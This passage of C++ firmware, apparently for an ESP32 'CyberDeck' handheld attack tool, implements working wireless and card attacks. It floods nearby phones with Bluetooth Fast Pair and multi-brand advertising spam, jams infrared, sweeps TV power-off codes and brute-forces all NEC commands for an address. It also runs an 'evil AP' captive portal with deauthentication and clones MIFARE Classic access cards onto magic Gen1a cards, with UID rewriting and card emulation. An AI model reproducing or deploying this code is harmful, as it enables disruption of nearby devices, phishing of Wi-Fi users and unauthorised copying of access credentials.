  if (bleFim || millis() - bleInicio > bleDuracao + 5000) {   // rede de seguranca se a pilha nao devolver
    paraVarreduraBle();
    eventoLog("ble: %u dispositivos, %u pacotes, %u com nome", (unsigned)bleQtd, (unsigned)bleCbN, (unsigned)bleCbNome);
    if (atual == BT_SCAN) redesenha(TUDO);
  }
}
static void cuidaSpamBle();
static void paraSpamBle() {
  bool estava = spamAtivo;
  if (blePronto) { if (ble_gap_adv_active()) BLE.getAdvertising().stop(); if (ble_gap_ext_adv_active(0)) ble_gap_ext_adv_stop(0); }
  spamAtivo = false;
  if (estava) eventoLog("ble spam: parado apos %lu anuncios", (unsigned long)spamTotal);
}
static void iniciaSpamBle(SpamBleModo modo) {
  if (spamAtivo) return;
  if (bleEstado == BLE_VARRANDO) paraVarreduraBle();
  if (apLigado) paraAp();
  if (!garanteBle()) { spamFalha = true; return; }
  spamModo = modo; spamFalha = false; spamTotal = 0; spamAtual = 0; spamInicio = millis(); spamProxima = 0; spamAtivo = true;
  uint8_t mac[6] = {}; int mr = ble_hs_id_copy_addr(0, mac, nullptr);
  if (mr == 0) Serial.printf("ble spam: mac publico=%02X:%02X:%02X:%02X:%02X:%02X\n", mac[5], mac[4], mac[3], mac[2], mac[1], mac[0]);
  else Serial.printf("ble spam: mac indisponivel rc=%d\n", mr);
  eventoLog("ble spam: iniciado (%s, 30 s no maximo), mac=%s", modo == SPAM_FASTPAIR ? "Fast Pair" : "multi-marca", BLE.getAddress().toString().c_str());
  cuidaSpamBle();
}
static void cuidaSpamBle() {
  if (!spamAtivo) return;
  uint32_t m = millis();
  if (m - spamInicio >= 30000) { paraSpamBle(); if (atual == BT_SPAM || atual == BT_SPAM_MARCAS) redesenha(TUDO); return; }
  if ((int32_t)(m - spamProxima) < 0) return;
  BLEAdvertising adv = BLE.getAdvertising(); if (ble_gap_adv_active()) adv.stop();
  adv.setType(BLEAdvType::ConnectableScannable); adv.setInterval(100, 100);
  BLEAdvertisementData dados; BTStatus r;
  if (spamModo == SPAM_FASTPAIR) {
    static const uint32_t MODELOS[] = {0x000006, 0x00000D, 0x000007, 0x000008, 0x0000F0, 0x0001F0, 0xF52494, 0x821F66};
    uint8_t modelo[3]; blefp::gravaModelo(MODELOS[spamTotal % 8], modelo);
    dados.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
    dados.setName("CyberDeck");
    dados.setServiceData(BLEUUID((uint16_t)0xFE2C), modelo, sizeof modelo);
    adv.setAdvertisementData(dados); r = adv.start();
  } else {
    uint8_t idx = spamAtual % blespam::total(); spamAtual = (uint8_t)((idx + 1) % blespam::total());
    uint16_t empresa = 0; bool servico = false; uint8_t payload[32];
    size_t pn = blespam::dados(idx, empresa, servico, payload, sizeof payload);
    if (blespam::marca(idx) != blespam::APPLE) dados.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
    if (servico) dados.setServiceData(BLEUUID((uint16_t)0xFE2C), payload, pn);
    else if (pn) dados.setManufacturerData(empresa, payload, pn);
    adv.setAdvertisementData(dados); r = adv.start();
    if (!r) { eventoLog("ble spam: falha (%s) em %s", r.toString(), blespam::nome(idx)); spamFalha = true; paraSpamBle(); if (atual == BT_SPAM_MARCAS) redesenha(TUDO); return; }
  }
  if (!r) {
    eventoLog("ble spam: falha (%s)", r.toString()); spamFalha = true; paraSpamBle(); if (atual == BT_SPAM || atual == BT_SPAM_MARCAS) redesenha(TUDO); return;
  }
  spamTotal++; spamProxima = m + 200;
  if (spamTotal == 1 || spamTotal % 10 == 0) Serial.printf("ble spam: ativo=%d total=%lu\n", ble_gap_adv_active() || ble_gap_ext_adv_active(0), (unsigned long)spamTotal);
  if (atual == BT_SPAM && spamTotal % 5 == 0) redesenha(CORPO);
  if (atual == BT_SPAM_MARCAS && spamTotal % 5 == 0) redesenha(CORPO);
}
static bool irIniciaRx() {
  rmt_receive_config_t rx = {}; rx.signal_range_min_ns = 3000; rx.signal_range_max_ns = 30000000;
  esp_err_t r = rmt_receive(irCanal, irSimbolos, sizeof irSimbolos, &rx);
  if (r != ESP_OK) Serial.printf("ir: receive falhou (%d)\n", (int)r);
  return r == ESP_OK;
}
static bool irRecebido(rmt_channel_handle_t, const rmt_rx_done_event_data_t *d, void *) {
  if (!d->flags.is_last) return false;
  irN = min(d->num_symbols, sizeof irSimbolos / sizeof irSimbolos[0]);
  __sync_synchronize(); irPronto = true; return false;
}
static volatile bool irTxOcupado = false;
static uint32_t irTxPortadora = 0;
static void paraIrTx() {
  if (irTxCanal) { rmt_disable(irTxCanal); rmt_del_channel(irTxCanal); irTxCanal = nullptr; }
  if (irTxEncoder) { rmt_del_encoder(irTxEncoder); irTxEncoder = nullptr; }
  irTxFim = false; irTxOcupado = false; irTxPortadora = 0;
}
static bool irTxTerminou(rmt_channel_handle_t, const rmt_tx_done_event_data_t *, void *) { irTxFim = true; irTxOcupado = false; return false; }
static bool irTxAbre(uint32_t portadora) {
  if (irTxCanal && irTxPortadora == portadora) return true;
  if (irTxCanal) paraIrTx();
  rmt_tx_channel_config_t c = {}; c.gpio_num = (gpio_num_t)38; c.clk_src = RMT_CLK_SRC_DEFAULT;
  c.resolution_hz = 1000000; c.mem_block_symbols = 96; c.trans_queue_depth = 1;
  esp_err_t r = rmt_new_tx_channel(&c, &irTxCanal);
  rmt_copy_encoder_config_t ec = {};
  if (r == ESP_OK) r = rmt_new_copy_encoder(&ec, &irTxEncoder);
  rmt_carrier_config_t carrier = {}; carrier.frequency_hz = portadora; carrier.duty_cycle = 0.5;
  if (r == ESP_OK) r = rmt_apply_carrier(irTxCanal, &carrier);
  if (r == ESP_OK) r = rmt_enable(irTxCanal);
  rmt_tx_event_callbacks_t cb = {}; cb.on_trans_done = irTxTerminou;
  if (r == ESP_OK) r = rmt_tx_register_event_callbacks(irTxCanal, &cb, nullptr);
  if (r != ESP_OK) { Serial.printf("ir: canal tx falhou (%d)\n", (int)r); irTxFalha = true; paraIrTx(); return false; }
  irTxPortadora = portadora;
  return true;
}
static bool irTxManda(const rmt_symbol_word_t *s, uint8_t n, uint32_t portadora = 38000) {
  if (!s || !n) return false;
  if (!irTxAbre(portadora)) return false;
  irTxFim = false; irTxOcupado = true;
  rmt_transmit_config_t tx = {}; tx.flags.queue_nonblocking = 1;
  esp_err_t r = rmt_transmit(irTxCanal, irTxEncoder, s, (size_t)n * sizeof(rmt_symbol_word_t), &tx);
  if (r != ESP_OK) { Serial.printf("ir: envio falhou (%d)\n", (int)r); irTxFalha = true; irTxOcupado = false; paraIrTx(); return false; }
  return true;
}
static void cuidaIrTx() {
  if (!irTxFim) return;
  irTxFim = false;
  if (irJammerAtivo) {
    irJammerTotal++;
    if (irTxCanal && !irTxOcupado) {
      rmt_symbol_word_t s = {}; s.duration0 = 30000; s.level0 = 1; s.duration1 = 0; s.level1 = 0;
      if (!irTxManda(&s, 1)) { irJammerAtivo = false; irJammerFalha = true; }
    }
    if (atual == IR_JAMMER && irJammerTotal % 5 == 0) redesenha(CORPO);
    return;
  }
  if (irTvAtivo || irDescAtivo) return;
  paraIrTx(); eventoLog("ir: envio concluido");
  if (atual == IR_DETALHE) redesenha(TUDO);
}
static void enviaIr() {
  if (irSel < 0 || irSel >= (int)irQtd || irTxCanal) return;
  const irstore::Captura &c = irSalvos[irSel]; uint8_t n = 0;
  if (c.tipo == irstore::NEC) {
    irn::Pulso p[34]; if (!irn::montaNec(c.endereco, c.comando, p, 34)) return;
    n = 34;
    for (int i = 0; i < n; i++) {
      irTxSimbolos[i].duration0 = p[i].low; irTxSimbolos[i].level0 = 1;
      irTxSimbolos[i].duration1 = p[i].high; irTxSimbolos[i].level1 = 0;
    }
  } else {
    if (c.n < 1 || c.n > irstore::MAX_RAW) return;
    n = c.n;
    for (int i = 0; i < n; i++) {
      irTxSimbolos[i].duration0 = c.pulso[i][0]; irTxSimbolos[i].level0 = 1;
      irTxSimbolos[i].duration1 = c.pulso[i][1]; irTxSimbolos[i].level1 = 0;
    }
  }
  irTxFalha = false;
  if (!irTxManda(irTxSimbolos, n)) return;
  if (c.tipo == irstore::NEC) Serial.printf("ir: enviando NEC %04X/%02X pelo IO38\n", (unsigned)c.endereco, (unsigned)c.comando);
  else Serial.printf("ir: enviando sinal bruto (%u pulsos) pelo IO38\n", (unsigned)c.n);
}
static void irTvDispara() {
  if (!irTvAtivo || irTxOcupado) return;
  int idx = irTvIdx % irtv::total(); const irtv::Codigo &c = irtv::CODIGOS[idx];
  irn::Pulso p[irstore::MAX_RAW]; size_t n = irtv::monta(c, p, irstore::MAX_RAW);
  if (!n) { irTvAtivo = false; irTvFalha = true; return; }
  for (size_t i = 0; i < n; i++) {
    irTxSimbolos[i].duration0 = p[i].low; irTxSimbolos[i].level0 = 1;
    irTxSimbolos[i].duration1 = p[i].high; irTxSimbolos[i].level1 = 0;
  }
  irTxFalha = false;
  if (!irTxManda(irTxSimbolos, n, c.portadora)) { irTvAtivo = false; irTvFalha = true; return; }
  irTvUltimo = (uint8_t)idx; irTvTotal++;
  if (++irTvRepeticao < c.repeticoes) irTvProxima = millis() + 25;
  else { irTvRepeticao = 0; irTvIdx = (uint8_t)((idx + 1) % irtv::total()); irTvProxima = millis() + 130; }
  if (atual == IR_TVGONE) redesenha(TUDO);
  Serial.printf("ir tv: %s, %lu Hz\n", c.nome, (unsigned long)c.portadora);
}
static void paraIrDesc() { irDescAtivo = false; paraIrTx(); }
static void irDescDispara() {
  if (!irDescAtivo || irTxOcupado) return;
  if (irDescComando >= 256) {
    paraIrDesc(); if (atual == IR_DESCOBRE) redesenha(TUDO); return;
  }
  irn::Pulso p[34]; if (!irn::montaNec(irDescEndereco, (uint8_t)irDescComando, p, 34)) { paraIrDesc(); irDescFalha = true; return; }
  for (uint8_t i = 0; i < 34; i++) {
    irTxSimbolos[i].duration0 = p[i].low; irTxSimbolos[i].level0 = 1;
    irTxSimbolos[i].duration1 = p[i].high; irTxSimbolos[i].level1 = 0;
  }
  if (!irTxManda(irTxSimbolos, 34)) { paraIrDesc(); irDescFalha = true; return; }
  irDescComando++; irDescTotal = irDescComando;
  if (atual == IR_DESCOBRE && irDescComando % 4 == 0) redesenha(CORPO);
}
static void iniciaIrDesc() {
  uint32_t endereco = 0;
  if (strlen(irDescEnderecoTxt) != 4 || !irstore::hexN(irDescEnderecoTxt, 4, endereco)) { irDescFalha = true; return; }
  if (irTxCanal) paraIrTx();
  irDescEndereco = (uint16_t)endereco; irDescComando = 0; irDescTotal = 0; irDescProxima = 0;
  irDescFalha = false; irDescAtivo = true; irDescDispara();
}
static void cuidaIrDesc() {
  if (!irDescAtivo || irTxOcupado) return;
  uint32_t m = millis(); if ((int32_t)(m - irDescProxima) < 0) return;
  irDescDispara(); irDescProxima = m + 130;
}
static void paraIrJammer() { if (!irJammerAtivo && !irJammerFalha) return; irJammerAtivo = false; paraIrTx(); if (atual == IR_JAMMER) redesenha(TUDO); }
static void iniciaIrJammer() {
  if (irJammerAtivo) return;
  if (irTxCanal) paraIrTx();
  irJammerFalha = false; irJammerAtivo = true; irJammerTotal = 0;
  rmt_symbol_word_t s = {}; s.duration0 = 30000; s.level0 = 1; s.duration1 = 0; s.level1 = 0;
  if (!irTxManda(&s, 1)) { irJammerAtivo = false; irJammerFalha = true; }
  eventoLog("ir jammer: %s", irJammerAtivo ? "iniciado" : "falhou");
}
static void paraIrTv() {
  if (!irTvAtivo && !irTvFalha) return;
  irTvAtivo = false; irTvFalha = false; paraIrTx();
  if (atual == IR_TVGONE) redesenha(TUDO);
}
static void iniciaIrTv() {
  if (irTvAtivo) return;
  if (irTxCanal) paraIrTx();
  irTvFalha = false; irTvAtivo = true; irTvIdx = 0; irTvRepeticao = 0; irTvUltimo = 0; irTvTotal = 0; irTvProxima = 0;
  irTvDispara();
}
static void cuidaIrTv() {
  if (!irTvAtivo || irTxOcupado) return;
  uint32_t m = millis();
  if ((int32_t)(m - irTvProxima) < 0) return;
  irTvDispara();
}
static void paraIr() {
  paraIrTx(); if (!irCanal) return;
  rmt_disable(irCanal); rmt_del_channel(irCanal); irCanal = nullptr; irPronto = false;
}
static void iniciaIr() {
  if (irCanal) return;
  irTem = irNec = false; irPronto = false; irTransicoes = irTransMostra = 0; irNivel = digitalRead(39);
  rmt_rx_channel_config_t c = {}; c.gpio_num = (gpio_num_t)39; c.clk_src = RMT_CLK_SRC_DEFAULT; c.resolution_hz = 1000000; c.mem_block_symbols = 96;
  esp_err_t r = rmt_new_rx_channel(&c, &irCanal);
  if (r != ESP_OK) { Serial.printf("ir: canal falhou (%d)\n", (int)r); irCanal = nullptr; return; }
  rmt_rx_event_callbacks_t cb = {}; cb.on_recv_done = irRecebido;
  r = rmt_rx_register_event_callbacks(irCanal, &cb, nullptr);
  if (r == ESP_OK) r = rmt_enable(irCanal);
  if (r == ESP_OK && !irIniciaRx()) r = ESP_FAIL;
  if (r != ESP_OK) { Serial.printf("ir: inicio falhou (%d)\n", (int)r); paraIr(); return; }
  Serial.println("ir: receptor ativo em IO39");
}
static void cuidaIr() {
  cuidaIrTv(); cuidaIrDesc();
  if (irCanal) {
    int nivel = digitalRead(39);
    if (nivel != irNivel) { irNivel = nivel; irTransicoes++; }
  }
  uint32_t agora = millis();
  if (atual == IR_APRENDER && irTransicoes != irTransMostra && agora - irTransTempo >= 200) {
    irTransMostra = irTransicoes; irTransTempo = agora;
    Serial.printf("ir: %lu transicoes no IO39, nivel=%d\n", (unsigned long)irTransicoes, irNivel);
    redesenha(CORPO);
  }
  if (!irPronto) return;
  irPronto = false; size_t n = irN; irn::Pulso p[96];
  for (size_t i = 0; i < n; i++) p[i] = {irSimbolos[i].duration0, irSimbolos[i].duration1};
  irTem = true; irNec = irn::decodificaNec(p, n, irEndereco, irComando);
  if (irNec) {
    eventoLog("ir: NEC endereco=%04X comando=%02X", (unsigned)irEndereco, (unsigned)irComando);
    irGuardaNec(irEndereco, irComando);
  } else {
    Serial.printf("ir: %u simbolos, formato desconhecido, salvando bruto\n", (unsigned)n);
    for (size_t i = 0; i < n; i++) Serial.printf(" %u/%u:%u/%u", (unsigned)irSimbolos[i].level0, (unsigned)irSimbolos[i].level1, (unsigned)irSimbolos[i].duration0, (unsigned)irSimbolos[i].duration1);
    Serial.println();
    irGuardaBruto(p, n);
  }
  if (atual == IR_APRENDER) {
    paraIr(); atual = IR; irSel = -1; irApagando = false; pagina = 0; tqx = -1; redesenha(TUDO); return;
  }
  if (atual == IR_DETALHE) redesenha(TUDO);
  if (irCanal && !irIniciaRx()) paraIr();
}
static void iniciaAp() {
  paraConexao();
  procurando = false; WiFi.scanDelete(); portalErro = "";
  if (!montaPaginaPortal()) { apLigado = false; apFalhou = true; apMudou = true; Serial.printf("evil ap bloqueado: %s\n", portalErro); return; }
  apLigado = WiFi.mode(WIFI_AP) && wifimac::aplica(WIFI_IF_AP) && WiFi.softAP(apSsid, nullptr, apCanal, false, 4); apFalhou = !apLigado; apMudou = true; apAnimInicio = apLigado ? millis() : 0;
  if (apLigado) { esp_wifi_get_mac(WIFI_IF_AP, nossoApMac); iniciaPortal(); armaDeauth(); }
  else { WiFi.mode(WIFI_OFF); paraPortal(); }
  Serial.printf("evil ap %s, canal %d, ip %s\n", apLigado ? "ativo" : "falhou", apCanal, WiFi.softAPIP().toString().c_str());
}
// ---------- motor do modulo NFC: escanear (ler e guardar), clonar (gravar e conferir)
static void nfcResultado(bool ok, bool uid, const char *titulo, const char *detalhe) {
  nfcResOk = ok; nfcResUid = uid; snprintf(nfcResTitulo, sizeof nfcResTitulo, "%s", titulo); snprintf(nfcResDetalhe, sizeof nfcResDetalhe, "%s", detalhe);
  if (nfcLendoDump) { free(nfcLendoDump); nfcLendoDump = nullptr; } nfcLendo.dump = nullptr;
  nfcModo = NM_PARADO; nfcOcioso = true; nfcEst = NFC_ENVIA; nfcReqN = 0; nfcTent = 0; nfcMesmo = false;
  paraNfc(); atual = NFC_FIM; pagina = 0; tqx = -1; redesenha(TUDO);
}
static void nfcFalhaClone(const char *fmt, ...) {
  char d[120]; va_list a; va_start(a, fmt); vsnprintf(d, sizeof d, fmt, a); va_end(a);
  Serial.printf("clone: falhou: %s\n", d); nfcResultaPara = NFC; nfcResultado(false, false, "Clone falhou", d);
}
static void nfcCancelaOp() {
  dark.ativo = dark.testando = false; if (darkCalculando) darkCancela = 1;
  if (nfcLendoDump) { free(nfcLendoDump); nfcLendoDump = nullptr; } nfcLendo.dump = nullptr;
  nfcModo = NM_PARADO; nfcOcioso = true; nfcEst = NFC_ENVIA; nfcReqN = 0; nfcTent = 0; nfcMesmo = false;
}
static void nfcIniciaEscaneamento() {
  nfcCancelaOp(); nfcLendo = {}; nfcSetor = nfcCand = 0; nfcFalhas = 0; nfcMesmo = false;
  nfcModo = NM_ESCANEA; nfcSub = nfcRaw ? S_RESTORE : S_SAM; nfcT = millis() + 5;
  if (darkCalculando) return;
  if (nfcOk) nfcDrena();
}
static void nfcIniciaAlvo() {
  if (nfcSel < 0 || nfcSel >= NFC_MAX_GUARDADOS) return;
  const NfcGuardado &g = nfcGuardados[nfcSel];
  if (!g.dump || !g.blocos || g.setoresOk != g.setoresTotal) return;
  nfcCancelaOp(); if (nfcOk) nfcDrena(); nfcSetor = nfcCand = 0; nfcCandidatos.limpa(); nfcFalhas = 0; nfcMesmo = false;
  nfcModo = NM_ALVO; nfcSub = nfcRaw ? S_RESTORE : S_SAM; nfcT = millis() + 5;
}
static void nfcPreparaUidEmul() {
  nfcp::Cartao c = {};
  if (nfcEmOrdem < 0 || nfcEmOrdem > nfcQtd) nfcEmOrdem = 0;
  if (nfcEmOrdem < nfcQtd) { int i = nfcIndicePorOrdem(nfcEmOrdem); if (i >= 0) c = nfcGuardados[i].c; }
  if (c.b || c.uidN < 3) { c = {}; c.uidN = 4; c.uid[0] = 0xDE; c.uid[1] = 0xAD; c.uid[2] = 0xBE; c.uid[3] = 0xEF; }
  nfca::tresBytesUid(c, nfcEmUid); nfca::uidEmulado(nfcEmUid, nfcEmUidTxt);
}
static void nfcPreparaNdefEmul() {
  size_t n = 0; nfcEmNdefDeCartao = false;
  int extraido = -1;
  if (nfcEmOrdem >= 0 && nfcEmOrdem < nfcQtd) {             // cartao salvo/importado: usa o NDEF real do dump
    int i = nfcIndicePorOrdem(nfcEmOrdem);
    if (i >= 0) {
      const NfcGuardado &g = nfcGuardados[i];
      if (g.dump && g.paginas) extraido = ndef::extraiMensagem(g.dump, (size_t)g.paginas * 4, nfcEmNdef, sizeof nfcEmNdef - 2);
    }
  }
  if (extraido >= 0) { nfcEmNdefDeCartao = true; n = (size_t)extraido; }
  else {
    if (nfcNtagModo == NTAG_URL) { if (nfcNtagUrl[0]) n = ntagw::montaUri(nfcNtagUrl, nfcEmNdef, sizeof nfcEmNdef); }
    else if (nfcNtagModo == NTAG_TEXTO) { if (nfcNtagTexto[0]) n = ntagw::montaTexto(nfcNtagTexto, nfcEmNdef, sizeof nfcEmNdef); }
    else { if (nfcVcardNome[0]) n = ntagw::montaVCard(nfcVcardNome, nfcVcardTel, nfcVcardEmail, nfcEmNdef, sizeof nfcEmNdef); }
  }
  if (n > sizeof nfcEmNdef - 2) n = 0;
  nfcEmNdefLen = (uint16_t)n;
}
static void nfcIniciaEmulacao() {
  nfcCancelaOp(); if (nfcOk) nfcDrena();
  nfcPreparaUidEmul(); nfcPreparaNdefEmul(); nfcEmApdus = 0; nfcEmArquivo = 0; nfcEmRespN = 0; nfcFalhas = 0; nfcEmFalha = false;
  nfcModo = NM_EMULA; nfcSub = EM_CFG; nfcT = millis() + 5;
  const char *origem = nfcEmNdefDeCartao ? "do cartão salvo" : nfcNtagModo == NTAG_URL ? "URL" : nfcNtagModo == NTAG_TEXTO ? "texto" : "vCard";
  eventoLog("nfc: emulando cartao %s com NDEF %s (%u bytes)", nfcEmUidTxt, origem, (unsigned)nfcEmNdefLen);
}
static bool nfcPreparaTlvNtag() {
  uint8_t msg[280];
  size_t n = 0;
  if (nfcNtagModo == NTAG_URL) n = ntagw::montaUri(nfcNtagUrl, msg, sizeof msg);
  else if (nfcNtagModo == NTAG_TEXTO) n = ntagw::montaTexto(nfcNtagTexto, msg, sizeof msg);
  else n = ntagw::montaVCard(nfcVcardNome, nfcVcardTel, nfcVcardEmail, msg, sizeof msg);
  size_t tn = n ? ntagw::montaTlv(msg, n, nfcNtagTlv, sizeof nfcNtagTlv) : 0;
  if (!tn) { nfcNtagLen = 0; nfcNtagPaginas = 0; return false; }
  nfcNtagLen = (uint16_t)tn; nfcNtagPaginas = (uint16_t)ntagw::paginasPara(tn);
  return true;
}
static void nfcIniciaUid() {
  if (!nfca::leUidHex(nfcUidTxt, nfcUidNovo)) {
    nfcResultaPara = NFC_UID;
    nfcResultado(false, false, "UID inválido", "digite os 8 dígitos hexadecimais do UID (0-9 e A-F).");
    return;
  }
  nfcCancelaOp(); if (nfcOk) nfcDrena();
  nfcFalhas = 0;
  nfcModo = NM_UID; nfcSub = nfcRaw ? S_RESTORE : S_SAM; nfcT = millis() + 5;
  Serial.printf("nfc: aguardando Gen1a para gravar UID %02X:%02X:%02X:%02X\n",
                nfcUidNovo[0], nfcUidNovo[1], nfcUidNovo[2], nfcUidNovo[3]);
}
static void nfcIniciaGravarNtag() {
  if (!nfcPreparaTlvNtag()) {
    const char *d = nfcNtagModo == NTAG_URL ? "digite uma URL menor para o NDEF." : nfcNtagModo == NTAG_TEXTO ? "digite um texto menor para o NDEF." : "preencha o nome do contato (e reduza os campos se não couber).";
    nfcResultaPara = NFC_CRIAR; nfcResultado(false, false, "NTAG não gravado", d); return;
  }
  nfcCancelaOp(); if (nfcOk) nfcDrena();
  nfcNtagPag = 0; nfcFalhas = 0;
  nfcModo = NM_GRAVA_NTAG; nfcSub = G_POLL; nfcT = millis() + 5;
  if (nfcNtagModo == NTAG_VCARD) Serial.printf("nfc: gravando NTAG vCard '%s' '%s' '%s' (%u bytes, %u paginas)\n", nfcVcardNome, nfcVcardTel, nfcVcardEmail, (unsigned)nfcNtagLen, (unsigned)nfcNtagPaginas);
  else Serial.printf("nfc: gravando NTAG %s '%s' (%u bytes, %u paginas)\n", nfcNtagModo == NTAG_TEXTO ? "texto" : "URL", nfcNtagModo == NTAG_TEXTO ? nfcNtagTexto : nfcNtagUrl, (unsigned)nfcNtagLen, (unsigned)nfcNtagPaginas);
}
static void nfcGuardaSoInfo(const nfcp::Cartao &c);
static void nfcIniciaLeitura(const nfcp::Cartao &c) {
  int blocos = nfcp::totalBlocos(c), setores = nfcp::totalSetores(c); char u[30]; nfcp::hex(c, u);
  nfcLendo = {}; nfcLendo.c = c; nfcLendo.blocos = (uint16_t)blocos; nfcLendo.setoresTotal = (uint8_t)setores;
  nfcLendoDump = (uint8_t *)ps_malloc(blocos * 16); if (!nfcLendoDump) nfcLendoDump = (uint8_t *)malloc(blocos * 16);
  if (!nfcLendoDump) { Serial.println("nfc: sem memoria para o dump, guardando so' UID e tipo"); nfcGuardaSoInfo(c); return; }
  memset(nfcLendoDump, 0, blocos * 16); nfcLendo.dump = nfcLendoDump;
  nfcModo = NM_LENDO; nfcSetor = nfcCand = 0; nfcCandidatos.limpa(); dark.ativo = dark.testando = false; nfcSumiu = 0; nfcLeTent = 0; nfcSub = nfcRaw ? D_RESTORE : L_AUTH; nfcT = millis(); nfcIniLeitura = millis();
  Serial.printf("nfc: lendo %s (%s), %d blocos\n", u, nfcp::tipo(c), blocos);
  if (atual == NFC_ESCANEA) redesenha(TUDO);
}
static void nfcIniciaNtag(const nfcp::Cartao &c) {
  nfcLendo = {}; nfcLendo.c = c; nfcLendo.setoresTotal = 1;
  nfcLendoDump = (uint8_t *)ps_malloc(1024); if (!nfcLendoDump) { nfcGuardaSoInfo(c); return; }
  nfcModo = NM_LENDO; nfcBloco = 0; nfcLeTent = 0; nfcSub = U_READ; nfcT = millis(); nfcIniLeitura = millis();
  dark.ativo = dark.testando = false;
  Serial.println("nfc: lendo Ultralight/NTAG, paginas 0..255");
  if (atual == NFC_ESCANEA) redesenha(TUDO);
}
static void nfcGuardaNoAnel() {                      // fecha a operacao e poe o cartao no anel (mais novo primeiro)
  int i = nfcPos; if (nfcGuardados[i].dump) free(nfcGuardados[i].dump);
  nfcLendo.quando = millis(); nfcLendo.dump = nfcLendoDump; nfcGuardados[i] = nfcLendo; nfcLendoDump = nullptr; nfcLendo.dump = nullptr;
  nfcPos = (nfcPos + 1) % NFC_MAX_GUARDADOS; if (nfcQtd < NFC_MAX_GUARDADOS) nfcQtd++;
  nfcModo = NM_PARADO; nfcOcioso = true; nfcEst = NFC_ENVIA; nfcReqN = 0; nfcTent = 0; nfcMesmo = false; paraNfc();
  nfcPersiste();
  atual = NFC; pagina = 0; tqx = -1; redesenha(TUDO);
}
static void nfcGuardaSoInfo(const nfcp::Cartao &c) { // cartao sem leitura de memoria (credito, DESFire, Ultralight...): guarda UID/tipo
  nfcLendo = {}; nfcLendo.c = c; nfcLendoDump = nullptr; char u[30]; nfcp::hex(c, u);
  Serial.printf("nfc: guardado %s, %s (so' UID e tipo)\n", u, nfcp::tipo(c));
  nfcGuardaNoAnel();
}
static void nfcGuardaParcial() {                     // chaves desconhecidas ou cartao tirado: guarda o que ja' leu
  char u[30]; nfcp::hex(nfcLendo.c, u);
  Serial.printf("nfc: guardado parcial %s, %s, %u/%u setores em %lu ms\n", u, nfcp::tipo(nfcLendo.c), (unsigned)nfcLendo.setoresOk, (unsigned)nfcLendo.setoresTotal, (unsigned long)(millis() - nfcIniLeitura));
  nfcGuardaNoAnel();
}
static void nfcPriorizaChaveDestino() {
  const NfcGuardado &g = nfcGuardados[nfcSel]; bool b = (g.tipoB >> nfcSetor) & 1;
  int idx = nfcCandidatos.adiciona(g.chave[nfcSetor], b);
  if (idx >= 0) nfcCandidatos.lembra(nfcCandidatos.posicao(idx));
  nfcCand = 0;
}
static void nfcAchou(const nfcp::Cartao &c, uint32_t m) {
  char d[120], u[30]; nfcp::hex(c, u);
  Serial.printf("nfc: cartao %s tipo=%s sak=%02X atqa=%04X uidN=%u B=%d\n", u, nfcp::tipo(c), c.sak, c.atqa, c.uidN, c.b ? 1 : 0);
  if (nfcModo == NM_ESCANEA && !nfcp::aceita(nfcFiltro, c)) { nfcSub = S_POLLA; nfcT = m + 100; return; }
  if (nfcModo == NM_ESCANEA) {
    if (c.sak == 0 && !c.b) { nfcIniciaNtag(c); return; }
    if (!nfcp::totalBlocos(c)) { nfcGuardaSoInfo(c); return; }   // credito/tag/etc: guarda UID e tipo
    nfcIniciaLeitura(c); return;
  }
  if (nfcModo == NM_UID) {
    if (c.b || c.uidN != 4 || !nfcp::totalBlocos(c)) {
      nfcResultaPara = NFC_UID;
      nfcResultado(false, false, "UID não gravado", "o destino precisa ser MIFARE Classic Gen1a de UID 4 bytes.");
      return;
    }
    nfcUidOrigem = c;
    nfcp::Cartao novo = c; memcpy(novo.uid, nfcUidNovo, 4); novo.uidN = 4;
    if (!nfca::montaBloco0(novo, nfcUidBloco)) {
      nfcResultaPara = NFC_UID;
      nfcResultado(false, false, "UID não gravado", "não foi possível montar o bloco 0 do cartão.");
      return;
    }
    nfcMagiaIdx = 0; nfcMagiaFalhou = false; nfcMagico = false;
    nfcBlocoW = 0; nfcProgresso = 0; nfcVerificando = false; nfcSumiu = 0;
    nfcSub = C_MAGIA;
    Serial.printf("uid: cartao %s (%s), alvo %02X:%02X:%02X:%02X\n", u, nfcp::tipo(c),
                  nfcUidNovo[0], nfcUidNovo[1], nfcUidNovo[2], nfcUidNovo[3]);
    if (atual == NFC_UID) redesenha(TUDO);
    return;
  }
  if (nfcModo != NM_ALVO) return;
  const NfcGuardado &g = nfcGuardados[nfcSel];
  if (nfcp::igual(c, g.c)) {                         // cartao original ainda no leitor: nao e' o destino
    if (!nfcMesmo) { nfcMesmo = true; Serial.println("clone: cartao original no leitor, tire ele"); if (atual == NFC_ALVO) redesenha(TUDO); }
    nfcSub = S_POLLA; nfcT = m + 150; return;
  }
  nfcMesmo = false;
  if (!nfcp::totalBlocos(c)) { snprintf(d, sizeof d, "o cartão destino é %s; só dá para gravar MIFARE Classic.", nfcp::tipo(c)); nfcResultado(false, false, "Não dá para clonar", d); return; }
  if (nfcp::totalBlocos(c) < g.blocos) { nfcResultado(false, false, "Não dá para clonar", "o cartão destino tem menos memória que o original."); return; }
  nfcDestino = c; nfcModo = NM_GRAVANDO; nfcMagiaIdx = 0; nfcMagiaFalhou = false; nfcMagico = false;
  nfcBlocoW = 0; nfcProgresso = 0; nfcVerificando = false; nfcSetor = 0; nfcSumiu = 0; nfcPriorizaChaveDestino();
  nfcSub = c.uidN == 4 ? C_MAGIA : (nfcRaw ? C_RESTORE : C_AUTH); // Gen1a so existe com UID de 4 bytes; senao vai direto para a gravacao comum
  Serial.printf("clone: destino %s (%s), origem %s\n", u, nfcp::tipo(c), g.setoresTotal == 16 ? "1K" : "4K");
  if (atual == NFC_ALVO) redesenha(TUDO);
}
static void nfcTerminaLeitura() {
  char u[30]; nfcp::hex(nfcLendo.c, u);
  eventoLog("nfc: guardado %s, %s, %u/%u setores, %u blocos em %lu ms", u, nfcp::tipo(nfcLendo.c), (unsigned)nfcLendo.setoresOk, (unsigned)nfcLendo.setoresTotal, (unsigned)nfcLendo.blocos, (unsigned long)(millis() - nfcIniLeitura));
  nfcGuardaNoAnel();
}
static void nfcAbortaLeitura(const char *detalhe) {
  Serial.printf("nfc: leitura parada em %lu ms: %s\n", (unsigned long)(millis() - nfcIniLeitura), detalhe);
  nfcGuardaParcial();
}
static void nfcAvancaSetor(uint32_t m) {
  nfcLendo.setoresOk++; nfcSetor++; nfcCand = 0; nfcSumiu = m; nfcLeTent = 0;
